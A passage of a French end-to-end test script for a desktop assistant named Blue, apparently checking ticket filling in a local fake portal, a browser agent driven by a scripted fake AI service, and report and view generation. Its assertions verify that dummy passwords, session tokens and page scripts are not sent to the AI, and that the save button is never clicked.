          && /Je propose la catégorie « Matériel > Imprimante »/.test(qCat2) && /j'abandonne ce ticket/.test(abandon) && /Quel est le problème \? Décrivez-le en une phrase\./.test(qObjet) && /Je propose la catégorie « Réseau > Wifi »/.test(qCat3) && /j'abandonne ce ticket/.test(abandon2)
          && /Je remplis le formulaire ouvert/.test(reprise),
          '« crée un ticket : … » : il propose la catégorie d\'après les mots de la demande et la fait confirmer, demande le message d\'erreur (« non » est une réponse), ce qui a été essayé, l\'impact et l\'urgence (un bouton ou le mot tapé), puis montre le ticket sur une carte ; sans navigateur relié, il le copie et ouvre le portail par le système ; « annule » abandonne ; « crée un ticket » seul fait d\'abord décrire le problème',
          { qCat, optCat, qErr, qEssais, qImpact, optImp, qUrg, carteT: carteT.slice(0, 200), lignesT, sansNav: sansNav.slice(0, 220), copie, sysT, qCat2, abandon, qObjet, qCat3, abandon2, reprise: reprise.slice(0, 80) });

        /* 4. le navigateur relié (un vrai Chromium, l'extension) : le site retrouvé par son nom dicté de travers, puis le ticket rempli dans le portail */
        ctxT = await pw.chromium.launchPersistentContext(fs.mkdtempSync(path.join(os.tmpdir(), 'blue-chromium-')), { headless: false, args: ['--disable-extensions-except=' + extT, '--load-extension=' + extT, '--no-first-run'] });
        ctxT.setDefaultTimeout(10000);
        let swT = ctxT.serviceWorkers()[0]; if (!swT) swT = await ctxT.waitForEvent('serviceworker', { timeout: 15000 });
        const idT = new URL(swT.url()).host;
        /* relié d'un « Relier » validé dans Blue : l'extension s'y présente seule (son port, réglé pour l'essai) */
        const fenT = await ctxT.newPage(); await fenT.goto('chrome-extension://' + idT + '/appairage.html');
        await fenT.evaluate(p => chrome.storage.local.set({ port: p }), PORT_NAV);
        r = await dire('Relie mon navigateur'); r = await confirmer();
        const relieT = await page.waitForFunction(() => window.bureau.navigateur.etat().then(e => e.relie), null, { timeout: 15000, polling: 200 }).then(() => true, () => false);
        await fenT.close();
        /* le portail, visité puis fermé : il est dans l'historique ; un autre onglet reste ouvert */
        const visite = await ctxT.newPage(); await visite.goto(urlP + '?session=secret-de-session#/accueil'); await attendre(600); await visite.goto(urlP.replace('/wm/', '/autre')); await attendre(300);
        reglage({ ia: null });
        r = await dire('Ouvre servis 24'); const carteS = r, lignesS = await lignesCarte();
        r = await confirmer(); await attendre(800);
        const ongletsS = ctxT.pages().map(x => x.url()), destS = (blueJson().destinations || []).find(d => /^Servis 24$/.test(d.libelle));
        r = await dire('Ouvre servis 24'); const encore = r; await attendre(600); const ongletsS2 = ctxT.pages().map(x => x.url());
        const recusS = await app.evaluate(() => ((global.blueEtat.navigateur || {}).recus || []).join('\n'));
        chk(relieT && /J'ouvre 127\.0\.0\.1:\d+\/wm, et je retiens que c'est « Servis 24 » \?/.test(carteS) && /Servix24 Self Service Portal/.test(lignesS[0] || '') && !!destS && destS.cible === urlP && ongletsS.filter(u => u === urlP).length === 1
          && /^J'ouvre Servis 24\./.test(encore) && ongletsS2.filter(u => u.split('#')[0] === urlP).length === 1 && ongletsS2.length === ongletsS.length && !/secret-de-session/.test(recusS) && !/Autre page/.test(recusS.split('\n').filter(l => /"pages"/.test(l)).join('\n')),
          'le navigateur relié, « ouvre servis 24 » (le nom dicté de travers d\'un site jamais dit à Blue) : il le retrouve dans l\'historique, montre son titre et son adresse sur une carte, l\'ouvre et le retient ; la fois suivante, l\'onglet déjà ouvert revient au lieu d\'un deuxième ; les paramètres de l\'adresse visitée ne viennent pas à Blue',
          { relieT, carteS: carteS.slice(0, 140), lignesS, destS, ongletsS, encore, ongletsS2, secret: /secret-de-session/.test(recusS) });

        /* le portail de tickets pas encore réglé : ses sites retenus d'abord, au lieu de lui faire coller l'adresse (son essai de la
           nuit du 02/12/2026 : il venait de retenir son portail par « ouvre … », et le ticket demandait l'adresse) */
        r = await dire('Crée moi un ticket pour une demande de licence Office pour un collègue'); const qPortail = r;
        await page.waitForFunction(() => ([...document.querySelectorAll('#blueIle .blue-rep')].pop() || document).querySelector('[data-choix]'), null, { timeout: 4000, polling: 100 }).catch(() => {});
        const optPortail = await options();
        r = await choisirO(/^Servis 24$/); const carteP = r, lignesP = await lignesCarte();
        r = await confirmer(); const apresP = r, ticketsP = blueJson().tickets || {};
        r = await dire('annule'); const abandonP = r;
        chk(/Je ne connais pas encore votre portail de tickets\. Est-ce l'un de vos sites \?/.test(qPortail) && optPortail[0] === 'Servis 24' && optPortail.includes('Messagerie') && optPortail[optPortail.length - 1] === 'Une autre adresse' && !/Collez/.test(qPortail)
          && /Je retiens ce portail pour vos tickets \?/.test(carteP) && /Servis 24/.test(lignesP[0] || '') && ticketsP.url === urlP && ticketsP.nom === 'Servis 24' && !/Collez/.test(apresP) && /j'abandonne ce ticket/.test(abandonP),
          'le ticket sans portail réglé : il propose ses sites retenus, le dernier retenu d\'abord (« Servis 24 »), et « Une autre adresse », au lieu de lui faire coller son adresse ; choisi, une carte le retient pour les tickets, puis les questions du ticket viennent',
          { qPortail: qPortail.slice(0, 160), optPortail, carteP: carteP.slice(0, 120), lignesP, apresP: apresP.slice(0, 160), ticketsP, abandonP: abandonP.slice(0, 80) });

        reglage({ ia: null, tickets: TICKETS });
        r = await dire('J\'ai un souci avec Outlook qui ne s\'ouvre plus depuis ce matin, crée un ticket'); r = await dire('oui');
        r = await dire('Erreur 0x800 : impossible d\'ouvrir la fenêtre'); r = await dire('rien'); r = await dire('élevé'); r = await choisirO(/^Faible$/);
        const lignesT2 = await lignesCarte(); let n0 = await nReps();
        await page.evaluate(() => { const b = [...document.querySelectorAll('#blueIle .blue-carte [data-ok]')].pop(); if (b) b.click(); });
        await page.waitForFunction(n => [...document.querySelectorAll('#blueIle .blue-rep')].slice(n).some(x => /C'est prêt dans|ne vois pas le formulaire|Ce n'a pas été fait/.test(x.textContent)) && !document.getElementById('blueQ').disabled && !window.blue.ile.engine.parle, n0, { timeout: 45000, polling: 200 }).catch(() => {});
        const pret = await page.evaluate(() => ([...document.querySelectorAll('#blueIle .blue-rep')].pop() || {}).textContent || '');
        const portailP = ctxT.pages().filter(x => x.url().split('#')[0] === urlP).pop(), etatP = portailP ? await portailP.evaluate(() => Object.assign({}, window.portail, { sujetVu: (document.getElementById('sujet') || {}).value, urgenceVue: ((document.querySelector('#urgence .k-input') || {}).textContent), catVue: (document.getElementById('cat') || {}).value, util: (document.getElementById('util') || {}).value })) : null;
        const annuleT = await cliquerAnnuler(); await attendre(600);
        const apresAnnule = portailP ? await portailP.evaluate(() => ({ sujet: window.portail.sujet, enregistre: window.portail.enregistre })) : null;
        chk(lignesT2.length === 5 && /Sujet.*J'ai un souci avec Outlook qui ne s'ouvre plus depuis ce matin/.test(lignesT2[0]) && /C'est prêt dans Servix24 : le sujet, la description, l'impact, l'urgence et la catégorie sont remplis\./.test(pret) && /je n'enregistre rien à votre place/.test(pret)
          && !!etatP && etatP.ouvertPar === 'logiciel' && etatP.sujet === 'J\'ai un souci avec Outlook qui ne s\'ouvre plus depuis ce matin' && etatP.sujetVu === etatP.sujet
          && /^J'ai un souci avec Outlook qui ne s'ouvre plus depuis ce matin\.\nMessage d'erreur : Erreur 0x800 : impossible d'ouvrir la fenêtre\.\nPoste : /.test(etatP.description) && etatP.impact === 'Élevé' && etatP.urgence === 'Faible' && etatP.urgenceVue === 'Faible'
          && etatP.categorie === 'Informatique > Logiciel > Messagerie' && etatP.catVue === 'Messagerie' && etatP.util === 'Awa Koffi' && etatP.enregistre === 0 && /Annuler/.test(annuleT || '') && apresAnnule.sujet === '' && apresAnnule.enregistre === 0,
          'le ticket, le navigateur relié : après la carte, il ouvre le portail, clique la tuile de la catégorie (qui n\'est pas un bouton), attend le formulaire, puis remplit le sujet, la zone de texte enrichi, la liste d\'impact (ouverte par sa flèche), la liste d\'urgence (faite maison) et la recherche de catégorie ; il ne clique jamais « Enregistrer » ; « Annuler » rend au formulaire ce qu\'il avait',
          { lignesT2, pret: pret.slice(0, 300), etatP, annuleT, apresAnnule });

        /* le formulaire introuvable (une catégorie sans bouton sur l'accueil) : il le dit, propose ce qui se clique, et « remplis le ticket » reprend le même ticket une fois le formulaire ouvert */
        r = await dire('Crée un ticket : le wifi de la salle de réunion ne marche plus'); r = await dire('oui'); r = await dire('aucun'); r = await dire('rien'); r = await dire('moyen'); r = await dire('moyen');
        n0 = await nReps();
        await page.evaluate(() => { const b = [...document.querySelectorAll('#blueIle .blue-carte [data-ok]')].pop(); if (b) b.click(); });
        await page.waitForFunction(n => [...document.querySelectorAll('#blueIle .blue-rep')].slice(n).some(x => /C'est prêt dans|ne vois pas le formulaire|Ce n'a pas été fait/.test(x.textContent)) && !document.getElementById('blueQ').disabled && !window.blue.ile.engine.parle, n0, { timeout: 45000, polling: 200 }).catch(() => {});
        const introuvable = await page.evaluate(() => ([...document.querySelectorAll('#blueIle .blue-rep')].pop() || {}).textContent || ''), gestesI = await page.evaluate(() => [...([...document.querySelectorAll('#blueIle .blue-rep')].pop() || document).querySelectorAll('.blue-go')].map(b => b.textContent));
        r = await dire('Clique sur Ticket Matériel'); r = await confirmer(); await attendre(900);
        r = await dire('Remplis le ticket'); n0 = await nReps();
        await page.evaluate(() => { const b = [...document.querySelectorAll('#blueIle .blue-carte [data-ok]')].pop(); if (b) b.click(); });
        await page.waitForFunction(n => [...document.querySelectorAll('#blueIle .blue-rep')].slice(n).some(x => /C'est prêt dans|ne vois pas le formulaire|Ce n'a pas été fait/.test(x.textContent)) && !document.getElementById('blueQ').disabled && !window.blue.ile.engine.parle, n0, { timeout: 45000, polling: 200 }).catch(() => {});
        const repris = await page.evaluate(() => ([...document.querySelectorAll('#blueIle .blue-rep')].pop() || {}).textContent || '');
        const portail2 = ctxT.pages().filter(x => x.url().split('#')[0] === urlP).pop(), etat2 = portail2 ? await portail2.evaluate(() => Object.assign({}, window.portail)) : null;
        chk(/J'ai ouvert Servix24, mais je ne vois pas le formulaire du ticket/.test(introuvable) && /dites « remplis le ticket »/.test(introuvable) && gestesI.some(g => /Cliquer sur « Ticket Matériel »/.test(g)) && gestesI.some(g => /Remplir le ticket/.test(g))
          && /C'est prêt dans Servix24/.test(repris) && !!etat2 && etat2.ouvertPar === 'materiel' && etat2.sujet === 'Le wifi de la salle de réunion ne marche plus' && etat2.categorie === 'Informatique > Réseau > Wifi' && etat2.enregistre === 0 && recus.length === avantIA,
          'quand le formulaire ne s\'ouvre pas de lui-même (aucun bouton réglé pour cette catégorie), il le dit au lieu de rester bloqué, propose ce qui se clique dans la page, et « remplis le ticket » reprend le même ticket dans le formulaire une fois ouvert ; rien n\'est parti vers une IA',
          { introuvable: introuvable.slice(0, 300), gestesI, repris: repris.slice(0, 200), etat2, envois: recus.length - avantIA });

        /* 5. l'agent du navigateur (03/12/2026 ; le propriétaire : « je n'ai pas encore le fonctionnement agentique que je
           veux … il n'arrive pas à remplir le formulaire de ticket ») : l'IA lit la page et décide elle-même. Un portail
           inventé (« Servix Nuage ») fait de composants (ses tuiles et son formulaire dans des ombres, « shadow DOM »), une
           liste faite maison, une zone de texte enrichi, une liste déroulante, un mot de passe pré-rempli et un bouton
           « Enregistrer » ; un faux service au format d'NVIDIA lit les numéros des éléments dans ce que Blue lui envoie */
        const PORTAIL_N = `<!doctype html><meta charset="utf-8"><title>Servix Nuage</title><body style="font:15px sans-serif"><sp-app></sp-app><script>
window.portailO = { titre: '', categorie: '', details: '', priorite: 'Basse', utilisateur: '', enregistre: 0, ouvert: 0 };
class SpForm extends HTMLElement { connectedCallback() { const r = this.attachShadow({ mode: 'open' });
  r.innerHTML = '<h2>Nouvel incident</h2><div class="champ"><span>Utilisateur</span> <input id="util"><ul id="sug" hidden></ul><div class="m42-error-text">Le champ doit être renseigné</div></div>'
    + '<div><span id="lt">Titre</span> <input id="titre" aria-labelledby="lt"></div>'
    + '<div><span>Catégorie</span><div id="cat" role="combobox" tabindex="0" aria-expanded="false" style="cursor:pointer;border:1px solid #999;padding:4px;width:200px">Choisir…</div><div id="opts" hidden><div role="option">Logiciel</div><div role="option">Matériel</div><div role="option">Réseau</div></div></div>'
    + '<div><span>Détails</span><div id="det" contenteditable="true" style="min-height:40px;border:1px solid #999"></div></div>'
    + '<div><label for="prio">Priorité</label> <select id="prio"><option>Basse</option><option>Moyenne</option><option>Haute</option></select></div>'
    + '<div><label for="code">Code d&#39;accès</label> <input id="code" type="password" value="motdepasse-secret"></div><button id="enr">Enregistrer</button>';
  const $ = i => r.getElementById(i);
  $('titre').addEventListener('input', e => portailO.titre = e.target.value);
  $('util').addEventListener('input', e => { const v = e.target.value.toLowerCase(), l = ['Awa Koffi', 'Paul Martin'].filter(n => v.length >= 2 && n.toLowerCase().includes(v)); $('sug').innerHTML = l.map(n => '<li role="option">' + n + '</li>').join(''); $('sug').hidden = !l.length;
    for (const li of $('sug').querySelectorAll('li')) li.addEventListener('click', () => { $('util').value = li.textContent; portailO.utilisateur = li.textContent; $('sug').hidden = true; }); });
  $('cat').addEventListener('click', () => { $('opts').hidden = false; $('cat').setAttribute('aria-expanded', 'true'); });
  for (const o of r.querySelectorAll('[role=option]')) o.addEventListener('click', () => { $('cat').textContent = o.textContent; portailO.categorie = o.textContent; $('opts').hidden = true; });
  $('det').addEventListener('input', () => portailO.details = $('det').innerText);
  $('prio').addEventListener('change', e => portailO.priorite = e.target.value);
  $('enr').addEventListener('click', () => portailO.enregistre++); } }
class SpApp extends HTMLElement { connectedCallback() { const r = this.attachShadow({ mode: 'open' });
  r.innerHTML = '<style>.tuile{cursor:pointer;padding:12px;border:1px solid #ccc;display:inline-block;margin:8px}</style><h1>Accueil du support</h1><div class="tuile" id="t1"><span class="material-icons">change_history</span> Signaler un incident</div><div class="tuile" id="t2"><span class="material-icons">add_task</span> Faire une demande</div><div id="f"></div>';
  r.getElementById('t1').addEventListener('click', () => setTimeout(() => { portailO.ouvert++; r.getElementById('f').innerHTML = '<sp-form></sp-form>'; }, 400)); } }
customElements.define('sp-form', SpForm); customElements.define('sp-app', SpApp);
</script>`;
        const portailN = http.createServer((rq, rs) => { rs.writeHead(200, { 'Content-Type': 'text/html; charset=utf-8' }); rs.end(PORTAIL_N); });
        await new Promise(ok => portailN.listen(0, '127.0.0.1', ok));
        const urlN = 'http://127.0.0.1:' + portailN.address().port + '/sn/';
        const cleP = path.join(tmp, '.blue', 'pilote.cle'), cleI = path.join(tmp, '.blue', 'ia.cle'), avaitP = fs.existsSync(cleP) ? fs.readFileSync(cleP) : null, avaitI = fs.existsSync(cleI) ? fs.readFileSync(cleI) : null;
        try { fs.unlinkSync(cleP); } catch (e) { }
        fs.mkdirSync(path.join(tmp, '.blue'), { recursive: true }); fs.writeFileSync(cleI, 'nvapi-essai-agent\n');
        const dernierOutil = j => String(((j.messages || []).filter(x => x.role === 'tool').pop() || {}).content || '');
        const refDe = (t, n) => +((new RegExp('\\[(\\d+)\\] [^«\\n]*« ' + n + ' »').exec(String(t)) || [])[1] || 0);
        let tourA = 0;
        const foA = await fauxOuvert((tour, j) => {
          if (!j.tools) return [];
          const p = dernierOutil(j), n = tourA++;
          if (n === 0) return [appelO('a1', 'page__aller', { url: urlN })];
          if (n === 1) return [appelO('a2', 'page__cliquer', { ref: refDe(p, 'Signaler un incident') })];
          if (n === 2) return [appelO('a2b', 'page__choisir', { ref: refDe(p, 'Utilisateur'), valeur: 'Awa Koffi' }), appelO('a3', 'page__remplir', { ref: refDe(p, 'Titre'), valeur: 'Outlook ne s\'ouvre plus' }), appelO('a4', 'page__choisir', { ref: refDe(p, 'Catégorie'), valeur: 'Logiciel' }),
            appelO('a5', 'page__remplir', { ref: refDe(p, 'Détails'), valeur: 'Outlook ne s\'ouvre plus depuis ce matin.' }), appelO('a6', 'page__choisir', { ref: refDe(p, 'Priorité'), valeur: 'Haute' })];
          if (n === 3) return [appelO('a7', 'page__cliquer', { ref: refDe(p, 'Enregistrer') })];
          return [appelO('a8', 'terminer', { resume: 'Le formulaire de Servix Nuage est rempli : titre, catégorie, détails et priorité.' })];
        });
        let carteA = '', finA = '', etatA = null, carteG = '';
        try {
          reglage({ ia: { service: 'nvidia', url: foA.url, modeles: ['nvidia/essai-agent'], dabord: false }, pilote: {}, tickets: { nom: 'Servix Nuage', url: urlN } });
          r = await dire('Crée un ticket : Outlook ne s\'ouvre plus depuis ce matin'); r = await dire('aucun'); r = await dire('rien'); r = await dire('moyen'); r = await dire('élevé');
          await page.waitForSelector('#blueIle .blue-log > div:last-child .blue-carte [data-ok]', { timeout: 8000 }).catch(() => {});
          carteA = await page.evaluate(() => ([...document.querySelectorAll('#blueIle .blue-rep')].pop() || {}).textContent || '');
          const avantA = foA.requetes.length;
          n0 = await nReps();
          await page.evaluate(() => { const b = [...document.querySelectorAll('#blueIle .blue-carte [data-ok]')].pop(); if (b) b.click(); });
          await page.waitForFunction(n => [...document.querySelectorAll('#blueIle .blue-rep')].slice(n).some(x => /Servix Nuage est rempli|pas pu|j'arrête/.test(x.textContent)) && !window.blue.ile.engine.parle, n0, { timeout: 60000, polling: 200 }).catch(() => {});
          await attendre(400);
          finA = await page.evaluate(n => [...document.querySelectorAll('#blueIle .blue-rep')].slice(n).map(x => x.textContent).filter(t => /Servix Nuage est rempli|pas pu|j'arrête/.test(t)).pop() || '', n0);
          const pageN = ctxT.pages().filter(x => x.url().startsWith(urlN)).pop();
          etatA = pageN ? await pageN.evaluate(() => Object.assign({}, window.portailO)) : null;
          const outils = (((foA.requetes.find(x => x.corps && x.corps.tools) || {}).corps || {}).tools || []).map(x => x.function && x.function.name);
          const q0 = (foA.requetes.find(x => x.corps && x.corps.tools) || {}).corps || {}, sys = ((q0.messages || [])[0] || {}).content || '', dem = ((q0.messages || [])[1] || {}).content || '';
          const tout = JSON.stringify(foA.requetes.map(x => x.corps)), apresEnr = foA.requetes[4] ? dernierOutil(foA.requetes[4].corps) : '';
          /* une tâche dans le navigateur, dite comme on la dit : la carte de l'agent (puis « Annuler ») */
          r = await dire('Dans mon navigateur, abonne-moi à la lettre du site de la bibliothèque'); carteG = r;
          await page.evaluate(() => { const b = document.querySelector('#blueIle .blue-log > div:last-child .blue-carte [data-non]'); if (b) b.click(); }); await attendre(800);
          chk(/Je prépare ce ticket dans Servix Nuage \? L'IA d'NVIDIA \(NVIDIA, nemotron/.test(carteA) && /jamais un mot de passe/.test(carteA) && /Je ne l'enregistre pas/.test(carteA) && avantA === 0
            && outils.includes('page__lire') && outils.includes('page__choisir') && /navigateur de la personne/.test(sys) && /Servix Nuage/.test(dem) && /Outlook ne s'ouvre plus depuis ce matin/.test(dem) && /Ne clique pas le bouton qui enregistre/.test(dem)
            && /\[\d+\] champ « Titre »/.test(tout) && /\[\d+\] cliquable « Signaler un incident »/.test(tout) && !/change_history/.test(tout) && /« Utilisateur » = \\"\\" \(message : \\"Le champ doit être renseigné\\"\)/.test(tout) && /« Code d'accès » \(secret/.test(tout) && !/motdepasse-secret/.test(tout) && /Non cliqué : « Enregistrer »/.test(apresEnr)
            && !!etatA && etatA.ouvert === 1 && etatA.titre === 'Outlook ne s\'ouvre plus' && etatA.categorie === 'Logiciel' && /depuis ce matin/.test(etatA.details) && etatA.priorite === 'Haute' && etatA.utilisateur === 'Awa Koffi' && etatA.enregistre === 0
            && /Le formulaire de Servix Nuage est rempli/.test(finA) && /je n'enregistre rien à votre place/.test(finA) && /Ce que j'ai fait/.test(finA) && /remplit « Titre »/.test(finA)
            && /Je fais cette tâche dans votre navigateur avec l'IA d'NVIDIA/.test(carteG),
            'l\'agent du navigateur : le ticket confié à l\'IA d\'NVIDIA (la carte dit ce qui part, rien avant « Préparer ») ; elle lit le portail à travers ses composants (le nom d\'une tuile sans le mot de son icône, le message « doit être renseigné » sur la ligne de son champ), ouvre le formulaire par sa tuile, choisit l\'utilisateur dans les suggestions de sa recherche, remplit le titre, la liste faite maison, la zone de texte enrichi et la liste déroulante ; le mot de passe ne lui parvient jamais ; « Enregistrer » n\'est pas cliqué, et elle l\'apprend ; « dans mon navigateur, … » pose la carte de l\'agent',
            { carteA: carteA.slice(0, 260), avantA, outils, finA: finA.slice(0, 400), etatA, apresEnr: apresEnr.slice(0, 200), n: foA.requetes.length, carteG: carteG.slice(0, 160) });
        } finally {
          foA.fermer(); portailN.close();
          if (avaitI) fs.writeFileSync(cleI, avaitI); else { try { fs.unlinkSync(cleI); } catch (e) { } }
          if (avaitP) fs.writeFileSync(cleP, avaitP);
          reglage({ ia: null });
        }
      } catch (e) { chk(false, 'il demande au lieu de rester bloqué : ' + String(e && e.stack || e).slice(0, 500)); }
      if (ctxT) await ctxT.close().catch(() => {});
      await page.evaluate(() => window.bureau.navigateur.oublier().catch(() => {}));
      portailS.close(); reglage();
      if (cleSectionAvant) fs.writeFileSync(cleSection, cleSectionAvant);
      /* l'IA de la suite revient : la page se recharge sur les réglages d'avant */
      await Promise.all([page.waitForEvent('load'), app.evaluate(({ BrowserWindow }) => BrowserWindow.getAllWindows().find(w => /page\.html/.test(w.webContents.getURL())).webContents.reload())]).catch(() => {});
      await page.waitForFunction(() => window.blue && document.getElementById('blueIle'), null, { timeout: 15000 }).catch(() => {});
      await page.evaluate(() => { window.blue.nouvelle(); window.blue.etats.pinned = true; window.blue.ouvrir(); }).catch(() => {}); await attendre(500);
    }

    console.log('═══ UN RAPPORT À PARTIR DE PAGES WEB DONNÉES');
    {
      /* suggestion validée le 14/11/2026 (F3 sans service de recherche) : Blue lit les pages que la personne donne, sur le
         poste ; une carte dit ce qui part (leur texte seulement, vers l'IA) ; la réponse devient un Word, ses sources à la
         fin, écrites par Blue ; rien ne part avant la carte, et ni les scripts ni les styles des pages */
      const pagesR = http.createServer((rq, rs) => {
        if (rq.url.startsWith('/absente')) { rs.writeHead(404); return rs.end('non'); }
        if (rq.url.startsWith('/ailleurs')) { rs.writeHead(302, { Location: '/visites' }); return rs.end(); }
        if (rq.url.startsWith('/lente')) { setTimeout(() => { rs.writeHead(200, { 'Content-Type': 'text/html; charset=utf-8' }); rs.end('<!doctype html><meta charset="utf-8"><title>Une page lente</title><p>Elle arrive.</p>'); }, 800); return; }
        const corps = rq.url.startsWith('/visites') ? '<!doctype html><meta charset="utf-8"><title>Les visites</title><p>Les visites guidées durent une heure.</p>'
          : '<!doctype html><meta charset="utf-8"><title>Le port de Lom&#233;</title><style>.SECRET_STYLE{}</style><script>var x = "SECRET_SCRIPT";</script><h1>Le port</h1><p>Le port est ouvert la nuit &amp; le jour, l&#x27;&eacute;t&#233; aussi&#99999999;.</p><ul><li>Accès par la route</li></ul>';
        rs.writeHead(200, { 'Content-Type': 'text/html; charset=utf-8' }); rs.end(corps);
      });
      await new Promise(ok => pagesR.listen(0, '127.0.0.1', ok));
      const uR = 'http://127.0.0.1:' + pagesR.address().port;
      try {
        const avantR = recus.length;
        r = await dire('Fais un rapport « Port de Lomé » à partir de ces pages : ' + uR + '/port ' + uR + '/ailleurs ' + uR + '/absente');
        await page.waitForSelector('#blueIle .blue-log > div:last-child .blue-carte [data-ok]', { timeout: 8000 }).catch(() => {});
        const carteR = r, avantEnvoiR = recus.length, lignesR = await page.evaluate(() => [...([...document.querySelectorAll('#blueIle .blue-carte')].pop() || document).querySelectorAll('.blue-coche')].map(x => x.textContent));
        await confirmer(); r = await lireFin(/C'est fait|pas été/);
        const envoiR = recus.slice(avantEnvoiR).join('\n');
        let motR = null; try { motR = (dezip(fs.readFileSync(f('Port de Lomé.docx'))) || {})['word/document.xml'] || ''; } catch (e) { }
        chk(/J'envoie le texte de ces 2 pages à l'IA pour en faire un rapport, que j'écris en Word dans Documents \? Seulement ce texte, et seulement cette fois\./.test(carteR) && /Je n'ai pas pu lire 127\.0\.0\.1:\d+\/absente \(127\.0\.0\.1 répond 404\)/.test(carteR)
          && lignesR.length === 2 && /Le port de Lomé/.test(lignesR[0]) && /Les visites/.test(lignesR[1]) && avantEnvoiR === avantR
          && recus.length === avantEnvoiR + 1 && /ouvert la nuit & le jour, l'été aussi/.test(envoiR) && /durent une heure/.test(envoiR) && !/SECRET_SCRIPT|SECRET_STYLE/.test(envoiR) && /chaque titre de partie seul sur sa ligne/.test(envoiR)
          && /^C'est fait : « Port de Lomé\.docx » est dans Documents, avec ses 2 sources à la fin\./.test(r) && !!motR
          && /<w:pStyle w:val="Heading2"\/><\/w:pPr><w:r><w:t[^>]*>Ce que disent ces pages/.test(motR) && /ouvert la nuit/.test(motR) && !/1500/.test(motR) && /Sources/.test(motR) && motR.includes(uR + '/port') && motR.includes(uR + '/visites'),
          '« fais un rapport à partir de ces pages : … » : les pages lues sur le poste (la redirection suivie, l\'absente dite, leurs entités lues, même une impossible) ; une carte, page par page, et rien ne part avant elle ; puis leur texte seul (ni script ni style) part une fois ; la réponse devient un Word, ses parties en titres, sans la phrase à chiffres, ses sources à la fin', { carteR: carteR.slice(0, 300), lignesR, envois: recus.length - avantR, r, motR: (motR || '').replace(/<[^>]+>/g, ' ').replace(/\s+/g, ' ').slice(0, 400) });
        const annuleR = await cliquerAnnuler(), partiR = !fs.existsSync(f('Port de Lomé.docx'));
        r = await dire('Résume cette page : ' + uR + '/visites'); const carteRs = r, avantRs = recus.length;
        await confirmer(); const resumeR = await lireFin(/dentiste|pas été/), envoisRs = recus.length - avantRs;
        const tropR = await dire('Fais un rapport à partir de ces pages : ' + [1, 2, 3, 4, 5, 6].map(i => uR + '/p' + i).join(' '));
        chk(/Annuler/.test(annuleR || '') && partiR && /J'envoie le texte de cette page à l'IA pour le résumer \?/.test(carteRs) && envoisRs === 1 && /rendez-vous chez le dentiste/i.test(resumeR) && /cinq pages au plus : j'en ai compté 6/.test(tropR) && recus.length === avantRs + 1,
          '« Annuler » met le rapport à la corbeille ; « résume cette page : … » : une carte, puis la réponse dans la discussion ; six pages : il en demande cinq au plus, et rien ne part', { annuleR, partiR, carteRs: carteRs.slice(0, 120), resumeR: resumeR.slice(0, 120), envoisRs, tropR });
        /* (l'idée 1 telle que dessinée, rattrapée le 01/12/2026) pendant qu'il lit les pages, une à une, la bande dit où il en
           est : « Rapport 1/3 », « Rapport 2/3 » */
        await page.fill('#blueQ', 'Fais un rapport à partir de ces pages : ' + uR + '/port ' + uR + '/lente ' + uR + '/lente2'); await page.press('#blueQ', 'Enter');
        const vusB = await page.evaluate(() => new Promise(ok => { const vus = [], t0 = Date.now(), i = setInterval(() => { const m = /Rapport \d\/\d/.exec((document.querySelector('#blueIle .blue-direct') || {}).textContent || ''); if (m && vus[vus.length - 1] !== m[0]) vus.push(m[0]);
          if (document.querySelector('#blueIle .blue-log > div:last-child .blue-carte [data-ok]:not(:disabled)') || Date.now() - t0 > 12000) { clearInterval(i); ok(vus); } }, 30); }));
        await attendre(400); const apresB = await page.evaluate(() => { const c = document.querySelector('#blueIle .blue-compact'), d = document.querySelector('#blueIle .blue-direct'); return c && c.classList.contains('vivant') && d ? d.textContent.trim() : ''; });
        await page.evaluate(() => { const n = [...document.querySelectorAll('#blueIle .blue-carte [data-non]')].pop(); if (n) n.click(); }); await attendre(500);
        chk(vusB.includes('Rapport 1/3') && vusB.includes('Rapport 2/3') && !/Rapport \d/.test(apresB), 'pendant qu\'il lit les pages d\'un rapport, une à une, la bande dit où il en est (« Rapport 1/3 », « Rapport 2/3 »), puis plus rien quand sa carte est posée', { vusB, apresB });
      } catch (e) { chk(false, 'un rapport à partir de pages web : ' + String(e && e.message || e).slice(0, 300)); }
      pagesR.close();
    }

    console.log('═══ LES VUES (COMME LES ARTEFACTS DE CLAUDE), SUR LE BUREAU');
    {
      /* le propriétaire, 18/11/2026 : « ajoute la fonctionnalité d'artefact pour créer des vues comme Claude ». Une vue de
         ventes.csv : la carte dit ce qui part (les noms des colonnes et leur genre) ; l'IA ne reçoit ni les valeurs ni le nom
         du fichier ; sa page s'ouvre dans une fenêtre à part, où les lignes du tableau arrivent par le processus principal,
         et d'où rien ne sort (ni requête, ni image, ni navigation : le serveur qui l'attend ne reçoit rien) ; son geste la
         rouvre. Une vue que l'IA dessine dans la discussion s'ouvre aussi dans sa fenêtre */
      fs.writeFileSync(f('vues-ventes.csv'), 'Date;Client;Montant\n01/11;Martin;120\n02/11;Awa;80\n03/11;Koffi;400\n');
      const avantV = recus.length, avantF = fuites.length, nV0 = (await app.evaluate(() => (global.blueEtat.vues || []).length));
      const fenetreVue = async titre => { for (let i = 0; i < 40; i++) { for (const w of app.windows()) { const t = await w.title().catch(() => ''); if (t === titre) return w; } await attendre(250); } return null; };
      r = await dire('Fais une vue de vues-ventes.csv');
      await page.waitForSelector('#blueIle .blue-log > div:last-child .blue-carte [data-ok]', { timeout: 8000 }).catch(() => {});
      const carteV = await page.evaluate(() => ([...document.querySelectorAll('#blueIle .blue-rep')].pop() || {}).textContent || '');
      await confirmer(); r = await lireFin(/Voici la vue|pas été/);
      /* la vue, lue par le processus principal (sa page a tenté de partir ailleurs : Playwright la perd de vue) */
      const vueN = (await app.evaluate(() => (global.blueEtat.vues || []).slice()))[nV0] || {};
      const LIRE = '({ titre: document.title, n: (document.getElementById("n") || {}).textContent, bloque: document.body.dataset.bloque || "", envoye: document.body.dataset.envoye || "", premier: window.DONNEES && window.DONNEES[0], ia: !!document.querySelector(".blue-vue-ia"), url: location.protocol })';
      let dansV = null;
      for (let i = 0; i < 30 && vueN.id; i++) { dansV = await app.evaluate((e, a) => global.blueEtat.lireVue ? global.blueEtat.lireVue(a.id, a.code) : null, { id: vueN.id, code: LIRE }).catch(x => ({ erreur: x.message })); if (dansV && (dansV.bloque || dansV.envoye)) break; await attendre(250); }
      const wV = dansV && dansV.titre === 'Blue · Vue de vues-ventes.csv';
      const envoyeV = recus.slice(avantV).join('\n');
